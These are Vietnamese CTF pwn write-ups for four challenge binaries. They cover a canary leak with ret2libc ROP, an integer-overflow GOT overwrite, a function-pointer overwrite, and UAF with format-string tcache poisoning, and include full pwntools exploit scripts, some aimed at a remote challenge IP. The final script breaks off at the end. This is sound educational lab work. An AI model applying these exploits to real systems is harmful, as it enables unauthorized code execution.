<h1 align="center">A gift for AT23</h1>

# General

- Binary file: a_gift_for_AT23
  
- Architecture: x86-64
  
- Vulnerable: Buffer overflow

## Mitigation

<img width="852" height="211" alt="image" src="https://github.com/user-attachments/assets/83e8cb47-caa0-4cef-a6b1-bb56374d7bde" />

- Partial RELRO: bảng `GOT` và các dữ liệu quan trọng sẽ được sắp xếp nằm trước các biến toàn cục để tránh bị ghi đè do Buffer overflow.

- Canary: Cơ chế này sẽ chèn một giá trị ngẫu nhiên gọi là canary nằm trước saved rbp nhằm phát hiện các cuộc tấn công ghi đè chiếm quyền điều khiển chương trình.

- NX: Các phân vùng Stack/Heap bị chặn quyền execute.

- PIE: Địa chỉ phân vùng binary được tạo ngẫu nhiên.

# IDA

### main()

<img width="632" height="161" alt="image" src="https://github.com/user-attachments/assets/f32a6ed9-cb28-4b23-b19f-3978065b0d7a" />

Tại `main()` gọi `init()` sau đó thực thi hàm `gift()`.

### gift()

<img width="810" height="465" alt="image" src="https://github.com/user-attachments/assets/7bbf05dd-b6a0-496e-bb68-4b4f13e72620" />

Đầu tiên các biến cục bộ được khởi tạo.

Sau đó vòng lặp while được thiết lập với điều kiện ` v1 <= 1  `. Trong mỗi vòng lặp sẽ cho phép nhập vào 1 biến `buf` và in ra màn hình nội dung vừa nhập, sau đó `v1` tăng lên 1.

# BUG DETECTION

### gift()

<img width="887" height="466" alt="Screenshot 2026-12-21 144505" src="https://github.com/user-attachments/assets/3c078e8c-3a47-4755-a8af-1d338fa72eb2" />

Trong hàm `gift()` cho phép nhập vào 64 bytes trong khi biến `buf` chỉ có kích thước 24 bytes. Điều này tạo ra lỗ hổng Buffer overflow. Và nhờ vào vòng lặp while nên ta có thể khai thác lỗ hổng này 2 lần.

# EXPLOIT

## 1. Leak Canary

<img width="800" height="502" alt="image" src="https://github.com/user-attachments/assets/deec2450-bfd3-4117-bce0-5d1b74499f8d" />

Để nhắm vào các mục tiêu quan trọng phía sau thì cần bypass canary trước.

Đặc điểm của canary là luôn có null byte nằm ở đầu. Vì thế cần phải ghi đè từ buf đến hết null byte đó rồi in ra màn hình.

<br>

Tính offset từ buf đến canary:

<img width="791" height="497" alt="image" src="https://github.com/user-attachments/assets/6cf99bcc-c446-4270-bfb3-0ec63cccfa7a" />

Khoảng cách từ buf đến canary là 24 bytes cộng thêm ghi đè null bytes thì tổng là 25.

Gửi vào payload với 25 kí tự giống nhau để nối chuỗi tới canary.

<img width="926" height="492" alt="image" src="https://github.com/user-attachments/assets/3a691a02-bb3a-40bb-843a-186d2c19e019" />

### Script:

```py
p.sendafter(b'>',b'A'*0x19)     #payload 25 bytes 'A'
p.recvuntil(b'A'*0x19)          #lấy giá trị sau 25 bytes 'A'
canary=u64(b'\x00'+p.recv(7))  
log.info('canary: '+hex(canary))
```

Sau khi đã nối chuỗi đến canary xong thì đã leak được canary:

<img width="727" height="195" alt="image" src="https://github.com/user-attachments/assets/547f8981-f89e-4d85-9892-462c994328b9" />

## 2. Leak Libc

Ta cần leak libc bởi để tiếp tục khai thác thì ta cần gadget và các công cụ trong libc.
Tuy nhiên chỉ còn 1 lần nhập thì nếu leak libc thì không còn cơ hội ghi đè return address chuyển hướng tạo shell. 

### 2.1 Return to main

<img width="667" height="210" alt="image" src="https://github.com/user-attachments/assets/d53616bd-8f23-4753-94f3-b601e7c82b89" />

<img width="667" height="197" alt="Screenshot 2026-12-21 154552" src="https://github.com/user-attachments/assets/1eb8e0d1-b50d-437b-8142-9f5a57f9d56a" />

Khi debug một lúc trong chương trình thì có thể nhận thấy một chi tiết. Địa chỉ `main` luôn có byte cuối cố định là a2. 

<br>

Phân tích ret address:

<img width="941" height="491" alt="image" src="https://github.com/user-attachments/assets/a2c175b4-82e6-4703-8711-2b5148ed6441" />

Tại saved rip chứa địa chỉ tiếp theo thực thi tại `main+14`. Chương trình sau khi chạy xong `gift()` thì sẽ quay lại `main+14` thực thi tiếp.

`main` và `main+14` chỉ khác nhau byte cuối. Nếu thay đổi byte cuối thành lại a2 thì có thể cho chương trình quay lại đầu hàm `main`.

- Script:
  
```py
payload=b'A'*0x18
payload+=p64(canary)    #bypass canary
payload+=b'A'*8         
payload+=b'\xa2'        #saved rip overwrite
p.sendafter(b'>',payload)
```

<img width="715" height="215" alt="image" src="https://github.com/user-attachments/assets/997987af-6d5a-4e52-8d3d-102fed8214d0" />

Bây giờ chương trình sẽ quay lại hàm `main()` để thực thi và tiếp tục gọi `gift()`. Đây chính là kết quả mà ta cần để có thêm lần nhập Buffer overfow.

### 2.2 Libc leak

Sử dụng lần nhập đầu tiên khi quay lại `gift()` cho việc leak libc.

<img width="955" height="672" alt="image" src="https://github.com/user-attachments/assets/a084b00f-a6d9-4e26-880d-6955d2f42efc" />

Trước mắt ta đã xác định được 1 địa chỉ libc trong Stack. 

Offset từ buf đến địa chỉ libc:

<img width="932" height="556" alt="image" src="https://github.com/user-attachments/assets/3ade61b2-5c09-4b41-81c3-1cfe5f6f287f" />

Khi đã tính được offset là 0x40, tạo 1 payload chứa kí tự giống nhau nối chuỗi đến leak libc.

```py
p.sendafter(b'>',b'A'*0x40)  #payload 0x40 kí tự 'A'
p.recvuntil(b'A'*0x40)
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address = libc_leak - 0x2a641  #tính địa chỉ ngược về libc base
log.info('libc leak '+hex(libc_leak))
```

<img width="728" height="175" alt="image" src="https://github.com/user-attachments/assets/927204b7-24b7-4535-a52f-ab7420c95ee7" />

## 3. ROPchain (gọi system)

Khi đã có được địa chỉ libc base thì có thể thu thập các gadget để tạo chuỗi gọi system.  
Đầu tiên cần gadget "pop rdi" để lấy tham số '/bin/sh'.

Dùng lệnh ` ROPgadget --binary libc.so.6 | grep "pop rdi"`

<img width="560" height="160" alt="image" src="https://github.com/user-attachments/assets/dac32a6b-654d-44a3-bc23-ca1dc8c74cc2" />

Khi đã có offset gadget cần thiết thì xây dựng ROP chain:

Vì system nhận địa chỉ chứa chuỗi kí tự là tham số thứ nhất (rdi) nên ta đưa vào rdi địa chỉ chứa '/bin/sh'. Sau đó gọi system sẽ tạo shell cho ta.

- Script:
```py
pop_rdi = libc.address + 0x000000000003d61d    #libc base + offset 

payload=b'A'*0x18
payload+=p64(canary)
payload+=b'A'*8
payload+=p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))  #đưa argument vào rdi
payload+=p64(libc.sym['system'])    #gọi system
p.sendafter(b'>',payload)
```

Tại thời điểm hàm `gift()` kết thúc và chuyển hướng bằng ret address:

<img width="946" height="671" alt="image" src="https://github.com/user-attachments/assets/ab51b028-1e3d-4f77-a41b-1bd90265312e" />

Thời điểm gọi system:

<img width="937" height="466" alt="image" src="https://github.com/user-attachments/assets/e649133f-f360-42e0-9f4d-c79d80979c08" />

# RESULT

<img width="917" height="260" alt="image" src="https://github.com/user-attachments/assets/8b3ac314-78b6-426a-98ee-d24b8f6708e9" />

Thành công tạo shell trên server.

# Full Script:
```py
#!/usr/bin/env python3
from pwn import *
exe = ELF("./a_gift_for_AT23_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-2.44.so",checksec=False)
context.binary = exe

#p=process(exe.path)
p=remote('62.171.183.36',30011)

p.sendafter(b'>',b'A'*0x19)     
p.recvuntil(b'A'*0x19)
canary=u64(b'\x00'+p.recv(7))
log.info('canary: '+hex(canary))

payload=b'A'*0x18
payload+=p64(canary)
payload+=b'A'*8
payload+=b'\xa2'
p.sendafter(b'>',payload)

p.sendafter(b'>',b'A'*0x40)
p.recvuntil(b'A'*0x40)
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-0x2a641
log.info('libc leak '+hex(libc_leak))

pop_rdi=libc.address+0x000000000003d61d

payload=b'A'*0x18
payload+=p64(canary)
payload+=b'A'*8
payload+=p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload+=p64(libc.sym['system'])
p.sendafter(b'>',payload)

p.interactive()
```

<h1 align="center">TIỆM BIMBIM CỦA HNAIW</h1>

# General

- Binary file: chall
  
- Architecture: x86-64
  
- Vulnerable: Integer overflow

### Mitigation

<img width="916" height="215" alt="image" src="https://github.com/user-attachments/assets/04c52a80-c225-4405-9c34-feb961b94341" />

- Partial RELRO: bảng `GOT` và các dữ liệu quan trọng sẽ được sắp xếp nằm trước các biến toàn cục. Tuy nhiên vẫn nằm trong phân vùng có quyền `rw-`.
 
- NX: Các phân vùng Stack/Heap bị chặn quyền execute.

# IDA

### main()
<img width="937" height="666" alt="image" src="https://github.com/user-attachments/assets/13661759-f528-4247-a16f-ee8d195f3e21" />

Tại hàm `main()` đầu tiên tạo các biến cục bộ sau đó khởi tạo vòng lặp while lặp vô hạn.

Thực thi menu(): In ra các lựa chọn cho người dùng. 

Sau đó gọi scanf để nhận dữ liệu vào biến v7. Từ đó tùy vào giá trị mà chuyển đến thực thi các đoạn mã lệnh khác nhau.

- Case 1:

Gọi scanf nhập vào các biến v6, v5. Sau đó nếu `8*v6 <= 31` thì lấy v6 làm index thực hiện gán `table[v6] = v5`.

<br>

<img width="886" height="642" alt="image" src="https://github.com/user-attachments/assets/486eb58e-d5ff-42d7-94f6-7adcb23344fc" />

- Case 2:

Gọi scanf nhập vào biến v4. Sau đó nếu `8*v4 <= 31` thì lấy v4 làm index thực hiện in dữ liệu `table[v4]`.

- case 3:

Gọi scanf nhập vào biến note và gán `has_note = 1`.

- case 4:

Nếu `has_note == 1` thì gọi puts để in ra chuỗi trong note.

# BUG DETECTION

### int overflow & out of bounds
Xem lại các biến cục bộ được khai báo trong main:

<img width="420" height="142" alt="image" src="https://github.com/user-attachments/assets/ed1a81b8-139c-4d75-96d4-61d44ea940d6" />

Các biến v4, v6 đều là kiểu dữ liệu __int64 ( số nguyên dạng 64 bit)

Xem cách chương trình ép kiểu dữ liệu: 

<img width="817" height="516" alt="image" src="https://github.com/user-attachments/assets/d6a115a0-ba4a-4b6c-9548-ca0dfd03d051" />

Chú ý câu lệnh: `if ( 8 * (int)v6 <= 31 )`

Biến v6 vốn có kiểu dữ liệu __int64 bị ép kiểu về int chỉ 32 bit. Điều này làm dữ liệu bị tràn ngoài phạm vi của kiểu dữ liệu int, cho phép dữ liệu âm nếu giá trị đủ lớn.

Nhờ đó, mệnh đề if kiểm tra thỏa điều kiện <= 31. Biến v6 được đưa vào làm index để truy cập mảng `table[v6]` gây ra lỗ hổng out of bounds.

# EXPLOIT

Đầu tiên cần xác định vị trí của mảng `table` để xem có thể khai thác được gì.

<img width="930" height="315" alt="image" src="https://github.com/user-attachments/assets/23952ae1-23ae-4d75-ab23-5de26ac1c8eb" />

`table` nằm ở vùng nhớ DATA nơi chứa các biến toàn cục.

<br>

Bên trên `table` có dữ liệu ta có thể khai thác:

<img width="940" height="535" alt="image" src="https://github.com/user-attachments/assets/5836cbb1-41a5-4852-85df-e4d238ca934b" />

Đi về phía index âm của `table` là bảng `GOT` nơi chứa địa chỉ các hàm thực thi của libc. 

## 1. Leak libc

Tuy PIE tắt nhưng trong binary không có gadget hữu ích cho việc khai thác nên cần leak libc.

Tại case 2 có lệnh `printf("gia tri: %#lx\n", table[v4])`.

Sử dụng lỗ hổng out of bounds để in ra địa chỉ libc nằm trước `table`.

Tính index:

<img width="947" height="577" alt="image" src="https://github.com/user-attachments/assets/76ed0565-40b5-4b9e-9007-b6d534db6d47" />

Bây giờ dùng index này nhập vào để leak libc.

- Script:

```py
p.sendlineafter(b'lua chon>',b'2')   
p.sendlineafter(b'vi tri:',str(-15).encode()) #index
p.recvuntil(b'gia tri: ')
libc_leak=int(p.recvline()[:-1],16)
libc.address=libc_leak-0x60100
log.info('libc.address: '+hex(libc.address))
```

<img width="707" height="370" alt="image" src="https://github.com/user-attachments/assets/1af2f432-6bb3-4d2a-9659-b160f2704237" />

## 2. GOT overwrite

Trước đó ta thấy mitigation là Partial RELRO tức không chặn hoàn toàn quyền ghi. 

Tại case 1 có lệnh `table[v6] = v5`.

Dùng out of bounds để ghi đè bảng `GOT`. Bây giờ cần cân nhắc xem cần ghi đè system lên hàm nào.

<img width="737" height="257" alt="image" src="https://github.com/user-attachments/assets/40549b3b-b92a-41ab-9474-5b6df89fad07" />

Vì system cần có tham số thứ nhất là địa chỉ đến chuỗi '/bin/sh' nên ghi đè hàm `puts` sẽ khả thi. Vì tham số đầu của `puts` là note chính là biến mà ta có thể ghi đè.

Lúc này ta tính index đến `puts`:

<img width="935" height="576" alt="image" src="https://github.com/user-attachments/assets/c20b7435-2d73-4e29-b9e8-29839f9343a2" />

Nhập index vào ghi đè `puts` và truyền tham số.

- Script:

```py
p.sendlineafter(b'lua chon>',b'1')
p.sendlineafter(b'vi tri:',str(-16).encode())
p.sendlineafter(b'gia tri:',hex(libc.sym['system']).encode()) #got overwrite

p.sendlineafter(b'lua chon>',b'3')    #nhập vào note /bin/sh
p.sendlineafter(b'loi nhan:',b'/bin/sh\0')

p.sendlineafter(b'lua chon>',b'4')    #gọi system
```

<img width="930" height="327" alt="image" src="https://github.com/user-attachments/assets/e7c7f837-c96b-4e99-bc04-4daf9621c105" />

# RESULT

<img width="903" height="236" alt="image" src="https://github.com/user-attachments/assets/6793d63f-89ce-4772-a9c1-1a1e1cee958c" />

# Full Script:

```py
#!/usr/bin/env python3
from pwn import *
exe = ELF("./chall_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-2.39.so",checksec=False)
context.binary = exe

#p=process(exe.path)
p=remote('62.171.183.36',30017)

p.sendlineafter(b'lua chon>',b'2')
p.sendlineafter(b'vi tri:',str(-15).encode())
p.recvuntil(b'gia tri: ')
libc_leak=int(p.recvline()[:-1],16)
libc.address=libc_leak-0x60100
log.info('libc.address: '+hex(libc.address))

p.sendlineafter(b'lua chon>',b'1')
p.sendlineafter(b'vi tri:',str(-16).encode())
p.sendlineafter(b'gia tri:',hex(libc.sym['system']).encode())

p.sendlineafter(b'lua chon>',b'3')
p.sendlineafter(b'loi nhan:',b'/bin/sh\0')

p.sendlineafter(b'lua chon>',b'4')

p.interactive()
```
<br>

  <h1 align="center">===== GIẢI SAU THI =====</h1>

<br>

<h1 align="center">Free fire shop</h1>

# General

- Binary file: freefire

- Architecture: x86-64

- Vulnerable: Buffer overflow

### Mitigation

<img width="765" height="260" alt="image" src="https://github.com/user-attachments/assets/905e40a1-55df-48a2-86ef-3f7e1159bdfe" />

Trong bài này chủ yếu vướng phải mitigation sau:

- PIE: địa chỉ binary trở thành ngẫu nhiên.
 
# IDA 

### Các biến toàn cục

Chương trình thao thác chủ yếu với các biến toàn cục sau:

- gun_shop:

<img width="750" height="300" alt="Screenshot 2026-12-23 081545" src="https://github.com/user-attachments/assets/de976d9b-e177-4e4c-a74f-bd10dbe22ff3" />

`gun_shop` là danh sách các phần tử với cấu trúc:

<img width="457" height="162" alt="image" src="https://github.com/user-attachments/assets/e7f94c02-0771-42a1-8e85-938c8f34e08d" />

Danh sách này đã được lưu trữ từ lúc chương trình mới khởi tạo.

- inventory:

<img width="750" height="440" alt="image" src="https://github.com/user-attachments/assets/2902ef47-2501-417e-8e07-f6c21a9c7502" />

`inventory` cũng lưu danh sách có cấu trúc như `gun_shop`. Nhưng dữ liệu chưa được đưa vào.

- active_gun:

<img width="547" height="121" alt="image" src="https://github.com/user-attachments/assets/8cb3c762-187c-45d0-85d8-3390999853af" />

Biến này được dùng làm con trỏ đến phần tử `inventory` bất kì.

### main()

<img width="857" height="592" alt="image" src="https://github.com/user-attachments/assets/2df4b607-d041-4692-8d56-00f248b91648" />

Tại `main()` tạo vòng lặp while vô tận và cho phép người dùng nhập vào để chuyển hướng các hàm khác nhau. 

### 1. buy()

Cho người dùng nhập lựa chọn dữ liệu từ `gun_shop` rồi nhập index để copy dữ liệu qua `inventory`.

<img width="400" height="175" alt="image" src="https://github.com/user-attachments/assets/604728f2-8b18-43db-9214-8ade3f482448" />
<img width="30" height="175" alt="image" src="https://github.com/user-attachments/assets/1a973b2b-9fc7-471e-b4ae-186786b71a5c" />
<img width="400" height="175" alt="image" src="https://github.com/user-attachments/assets/ebf763c7-6f74-4988-89fb-49b552ddf8e3" />

### 2. sell()

Chọn 1 phần tử trong `inventory` để xóa dữ liệu trong đó.

### 3. choose_gun()

Chọn 1 phần tử trong `inventory` và đưa địa chỉ đó vào `active_gun`.

<img width="927" height="115" alt="image" src="https://github.com/user-attachments/assets/310ce875-2c9a-4f80-83e1-4b508151213a" />

### 4. change_desc()

<img width="685" height="285" alt="image" src="https://github.com/user-attachments/assets/0a631239-a67c-4e85-8421-60ecc973090f" />

In ra description hiện tại và thay đổi description mới.

### 5. shoot()

<img width="457" height="145" alt="image" src="https://github.com/user-attachments/assets/8a4a0a16-f88c-416a-a265-a2affea1af6a" />

Thực thi hàm trong `active_gun->function`.

### Meow_power()

<img width="282" height="120" alt="image" src="https://github.com/user-attachments/assets/f72ee3bf-795d-471f-af8c-512e1ac0d29a" />

Nằm ngoài luồng thực thi của chương trình có 1 hàm tạo shell.

# BUG DETECTION

- `change_disc`

<img width="682" height="282" alt="image" src="https://github.com/user-attachments/assets/6ceaf095-6529-4f0e-9d36-d4ac9f86d5a2" />

description chỉ chứa tối đa 80 bytes nhưng hàm read cho nhập 88 bytes gây ra lỗ hổng buffer overflow.

# EXPLOIT

## 1. Leak binary

Mục tiêu của ta sẽ là gọi `Meow_power()` để tạo shell nên cần leak binary.

<img width="682" height="320" alt="image" src="https://github.com/user-attachments/assets/67848073-fe93-4221-9397-94797c527ad4" />

Biến `active_gun` nằm ngay dưới `inventory` và chứa một địa chỉ binary.

Nối chuỗi 80 byte từ description xuống vừa chạm tới `active_gun` để leak địa chỉ.

Tạo một vùng dữ liệu tại `inventory[9]` rồi đưa vào `active_gun`:
```py
p.sendlineafter(b'>',b'1')  #buy
p.sendlineafter(b'>',b'0')
p.sendlineafter(b'>',b'9')

p.sendlineafter(b'>',b'5')  #choose_gun
p.sendlineafter(b'>',b'9')
```

Nhập vào description 80 bytes 'A':
```py
p.sendlineafter(b'>',b'4')  #change_disc
p.sendafter(b'>',b'A'*80)
```

<img width="700" height="300" alt="image" src="https://github.com/user-attachments/assets/779994be-7641-49c7-9df3-1172ff0c850b" />

<br><br>

Bây giờ gọi lại `change_disc` để in ra dữ liệu leak binary:
```py
p.sendlineafter(b'>',b'4')
p.recvuntil('A'*80)
exe_leak=u64(p.recv(6)+b'\x00\x00')
exe.address=exe_leak-0x47c0
print(hex(exe_leak))
```

<img width="747" height="275" alt="image" src="https://github.com/user-attachments/assets/fa005aa8-3ee0-4a9d-a008-c69ac2b29387" />

### 2. *function overwrite

Ta có khả năng ghi đè `active_gun` vậy nên có thể điều khiển được vị trí ghi đè (description).

Nhập vào địa chỉ để *function nằm trong vùng ghi đè rồi nhập vào hàm `Meow_power()`:
```py
payload=b'A'*80
payload+=p64(exe_leak-8)
p.sendafter(b'>',payload)  #active_gun overwrite

p.sendlineafter(b'>',b'4')  
p.sendafter(b'>',p64(exe.sym['Meow_power']))  #*function overwrite
```
<img width="630" height="200" alt="image" src="https://github.com/user-attachments/assets/944507e8-76fd-4884-b960-631aa9067993" />
<img width="630" height="40" alt="Screenshot 2026-12-23 100048" src="https://github.com/user-attachments/assets/8b1a2bef-7911-498a-bf14-efbc6ed8f76b" />
<img width="630" height="250" alt="image" src="https://github.com/user-attachments/assets/5dec65ae-aaf2-4ef0-b806-5b1f0d0bcc2a" />

<br><br>

Đưa lại `inventory[9]` vào `active_gun`, cuối cùng gọi `shoot()` để thực thi:
```py
p.sendlineafter(b'>',b'5')  #choose gun
p.sendlineafter(b'>',b'9')

p.sendlineafter(b'>',b'6')  #shoot
```

# RESULT

<img width="1822" height="521" alt="image" src="https://github.com/user-attachments/assets/430c4d2e-be76-41dc-a4a0-5e456d4e336b" />

# Full Script
```py
#!/usr/bin/env python
from pwn import *
context.binary=exe=ELF('./freefire')

p=process(exe.path)

p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'0')
p.sendlineafter(b'>',b'9')

p.sendlineafter(b'>',b'5')
p.sendlineafter(b'>',b'9')

p.sendlineafter(b'>',b'4')
p.sendafter(b'>',b'A'*80)

p.sendlineafter(b'>',b'4')
p.recvuntil('A'*80)
exe_leak=u64(p.recv(6)+b'\x00\x00')
exe.address=exe_leak-0x47c0
print(hex(exe_leak))

payload=b'A'*80
payload+=p64(exe_leak-8)
p.sendafter(b'>',payload)

p.sendlineafter(b'>',b'4')
p.sendafter(b'>',p64(exe.sym['Meow_power']))

p.sendlineafter(b'>',b'5')
p.sendlineafter(b'>',b'9')

p.sendlineafter(b'>',b'6')

p.interactive()
```

<h1 align="center">Pet shop</h1>

# GENERAL

- Binary file: pet_shop

- Architecture: x86-64

- Vulnerable: Use-After-Free, format string

### Mitigation

<img width="838" height="198" alt="image" src="https://github.com/user-attachments/assets/1a55335e-ff26-4cce-a5cd-e32c064ba451" />

# IDA

### Struct 

<img width="430" height="130" alt="image" src="https://github.com/user-attachments/assets/e2eee3f8-ab3e-4935-bbb5-9f0104a17b67" />

Chương trình sẽ thao tác chủ yếu với cấu trúc này.

### main:

<img width="920" height="691" alt="image" src="https://github.com/user-attachments/assets/5b6e5003-db2e-447c-9fa1-8732a35a71c4" />

Chương trình khởi tạo vòng lặp while vô tận và cho người dùng nhập để chọn các hàm thực thi.

### 1. buy_pet

<img width="902" height="626" alt="image" src="https://github.com/user-attachments/assets/9e3c32b6-bc4e-41a8-b855-bc3f3770de8d" />

Đâu tiên người dùng nhập v2, v3.

Sau đó, on trỏ `dest` được gán địa chỉ chunk heap mới được khởi tạo.

Chương trình sao chép dữ liệu từ `pet_shop[v2]` sang `dest` và cuối cùng gán `pet_inventory[v3] = dest`

### 2. sell_pet

<img width="628" height="338" alt="image" src="https://github.com/user-attachments/assets/9a45cd5b-41a1-4c80-9578-69654b0ebe40" />

Người dùng nhập vào index v1 để free vùng nhớ nằm trong `pet_inventory[1]`.

### 3. edit_pet

<img width="755" height="482" alt="image" src="https://github.com/user-attachments/assets/6152a6f2-2701-4213-8e07-b2b9c2873af3" />

Nhập index v1 để in ra dữ liệu trong name và description của `pet_inventory[1]`, sau đó nhập vào lại từ bàn phím.

# BUG DETECTION

### Use-After-Free

<img width="717" height="372" alt="image" src="https://github.com/user-attachments/assets/1479f39d-e168-4eae-b259-dae7fb20b190" />

Sau khi free chunk thì chương trình không xóa hay ghi đè con trỏ tới chunk đó gây ra lỗ hổng Use-After-Free.

### Format string

<img width="832" height="480" alt="image" src="https://github.com/user-attachments/assets/02e15ad4-757d-4492-a490-c03f289a2ec5" />

Tại đây hàm printf lấy name làm tham số thứ nhất (format), mà ta được ghi đè lên name. Từ đó tạo ra lỗ hổng format string.

# EXPLOIT

Với các lỗ hổng hiện tại thì mục tiêu sẽ là ghi đè fd pointer của tcache bins. Từ đó ta mới có khả năng ghi đè vùng nhớ để chuyển hướng chương trình. 

Ta sẽ cần Heap để tạo dữ liệu mã hóa safe-linking giả đưa vào fd pointer. 

Công thức mã hóa:

```py
fd = target ^ (pos >> 12)
```

Trong đó:

- fd: kết quả mã hóa
- target: địa chỉ đích được trỏ tới
- pos: địa chỉ chứa fd pointer

### 1. Leak Heap

Đầu tiên cần tạo và free 1 chunk để đưa vào tcache bins.

- Script:
```py
p.sendlineafter(b'>',b'1')    #tạo 1 chunk 
p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'0')

p.sendlineafter(b'>',b'2')    #free chunk đầu
p.sendlineafter(b'>',b'0')
```

<img width="702" height="445" alt="image" src="https://github.com/user-attachments/assets/88e81dc0-0bba-43ba-92a4-800ca5ae24bf" />

Quan sát chunk ta vừa free thì thấy giá trị nằm đầu tiên đó chính là fd pointer.

Vì là chunk duy nhất trong danh sách liên kết nên fd pointer này được mã hóa:

```py
fd = NULL ^ ( pos >> 12 )

=> fd = pos >> 12
```

<img width="842" height="485" alt="image" src="https://github.com/user-attachments/assets/ed34c73d-92bf-41da-aef3-0f8421e000b1" />

Giá trị fd có cấu trúc giống hệt heap base, chỉ có 3 bits cuối bị thiếu do đã bị dịch phải 12 bits.

Nếu như leak giá trị này ra và dịch trái 12 bit thì ta sẽ có được địa chỉ heap base.

Sử dụng hàm `edit_pet` để in giá trị nằm ở fd pointer:

```py
p.sendlineafter(b'>',b'3')    #in ra fd pointer
p.sendlineafter(b'>',b'0')
p.recvuntil(b'name: ')
heap_leak=u64(p.recv(5)+b'\x00'*3)
heap_leak=heap_leak<<12      #dịch trái 12 bits
log.info('heap leak: '+hex(heap_leak))
```

<img width="722" height="281" alt="image" src="https://github.com/user-attachments/assets/1c83546c-1843-45c1-8f2b-aadb1a9eef0a" />

# 2. Leak Stack & Libc

Trong cùng hàm `edit_pet` mà nãy ta dùng thì có lỗ hổng format string. Bây giờ vào stack xem có gì khai thác.

<img width="937" height="351" alt="image" src="https://github.com/user-attachments/assets/402c779e-4a8c-4087-bc3e-895b8d3132f5" />

Trong stack có địa chỉ stack và libc để leak và ta đã tính được vị trí của chúng để đưa vào format. 

Nãy đã gọi `edit_pet` để leak heap nhưng chưa nhập giá trị mới vào. Ghi vào %8$p và %13$p để in địa chỉ:

- Script:
```py
p.sendlineafter(b'>',b'%8$p%13$p')
p.sendlineafter(b'>',b'A')
p.recvuntil(b'to:')
data=p.recvline().split(b'0x')

stack_leak=int(data[1],16)
log.info('stack leak: '+hex(stack_leak))  

libc_leak=int(data[2],16)
libc.address=libc_leak-0x2a1ca
log.info('libc leak: '+hex(libc_leak))
```

# 3. FD POINTER OVERWRITE

Safe-linking -> fake chunk -> overwrite saved rip -> system

Khi đã có địa chỉ stack thì có thể tính offet đến saved rip. 

<img width="731" height="370" alt="image" src="https://github.com/user-attachments/assets/453b113a-946b-4ce0-88a1-21dc18ab9062" />

Địa chỉ mà ta leak được là rbp của main. Cần xem fkae chunk ở địa chỉ nào.

Name chỉ cho phép nhập 10 bytes, nếu đặt địa chỉ fake chunk ở ngay saved rip thì không đủ payload. Lấy địa chỉ thấp hơn để nhập xong name thì nhập payload vào description. Lấy địa chỉ rbp-0x10 để căn chỉnh đúng chia hết 0x10.

```py
pos=heap_leak+0x2f0  #vị trí fd pointer
target=stack_leak-0x10  #vị trí ghi đè
fake_chunk=target^(pos>>12)  #mã hóa safe-linking
```

Bây giờ free thêm 1 chunk nữa để đẩy cho bins có 2 phần tử hợp lệ:

```py
p.sendlineafter(b'>',b'2')
p.sendlineafter(b'>',b'0')
```

<img width="661" height="283" alt="image" src="https://github.com/user-attachments/assets/1a4d425c-25ba-4bbf-999b-98cc892463a0" />

Sau đó đưa fake chunk vào fd pointer:

```py
p.sendlineafter(b'>',b'3')
p.sendlineafter(b'>',b'0')
p.sendlineafter(b'>',p64(fake_chunk))
p.sendlineafter(b'>',b'a')
```

<img width="883" height="530" alt="image" src="https://github.com/user-attachments/assets/c48567b7-69d5-4523-92d1-146974137ee6" />

Khi đã đẩy được fake chunk vào bins thì malloc lần 1 để đẩy fake chunk lên đầu. Malloc lần nữa để lấy fake chunk.

```py
p.sendlineafter(b'>',b'1')  #malloc chunk đầu
p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'0')

p.sendlineafter(b'>',b'1')  #tạo fake chunk 
p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'0')
```

<img width="916" height="188" alt="image" src="https://github.com/user-attachments/assets/844b4044-5674-4a9f-a6c1-d9d444b29b94" />

Vùng stack đã vào `pet_inventory`. Gọi `edit_pet` để ghi đè ROPchain system['/bin/sh'] nữa để chuyển hướng chương trình tạo shell.

Cuối cùng nhập lựa chọn để break và thực thi.

```py
ret=libc.address+0x0000000000028a92
pop_rdi=libc.address+0x000000000010c08d

payload=b'a'*14
payload+=p64(ret)
payload+=p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload+=p64(libc.sym['system'])

p.sendlineafter(b'>',b'3')
p.sendlineafter(b'>',b'0')
p.sendlineafter(b'>',b'a')
p.sendlineafter(b'>',payload)

p.sendlineafter(b'>',b'4')  #thoát vòng lặp
```

# RESULT

<img width="1323" height="583" alt="image" src="https://github.com/user-attachments/assets/5f850930-e258-4d8d-a1a4-36ac1aad35d1" />

# Full Script

```py
#!/usr/bin/env python3

from pwn import *

exe = ELF("./pet_shop_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.39.so")

context.binary = exe

p=process(exe.path)

# HEAP LEAK
p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'0')

p.sendlineafter(b'>',b'2')
p.sendlineafter(b'>',b'0')

p.sendlineafter(b'>',b'3')
p.sendlineafter(b'>',b'0')
p.recvuntil(b'name: ')
heap_leak=u64(p.recv(5)+b'\x00'*3)
heap_leak=heap_leak<<12
log.info('heap leak: '+hex(heap_leak))

# STACK-LIBC LEAK
p.sendlineafter(b'>',b'%8$p%13$p')
p.sendlineafter(b'>',b'A')
p.recvuntil(b'to:')
data=p.recvline().split(b'0x')

stack_leak=int(data[1],16)
log.info('stack leak: '+hex(stack_leak))

libc_leak=int(data[2],16)
libc.address=libc_leak-0x2a1ca
log.info('libc leak: '+hex(libc_leak))

# TCACHE POISON
p.sendlineafter(b'>',b'2')
p.sendlineafter(b'>',b'0')

pos=heap_leak+0x2f0
target=stack_leak-0x10
fake_chunk=target^(pos>>12)

p.sendlineafter(b'>',b'3')
p.sendlineafter(b'>',b'0')
p.sendlineafter(b'>',p64(fake_chunk))
p.sendlineafter(b'>',b'a')

p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'0')

p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'1')
p.sendlineafter(b'>',b'0')

ret=libc.address+0x0000000000028a92
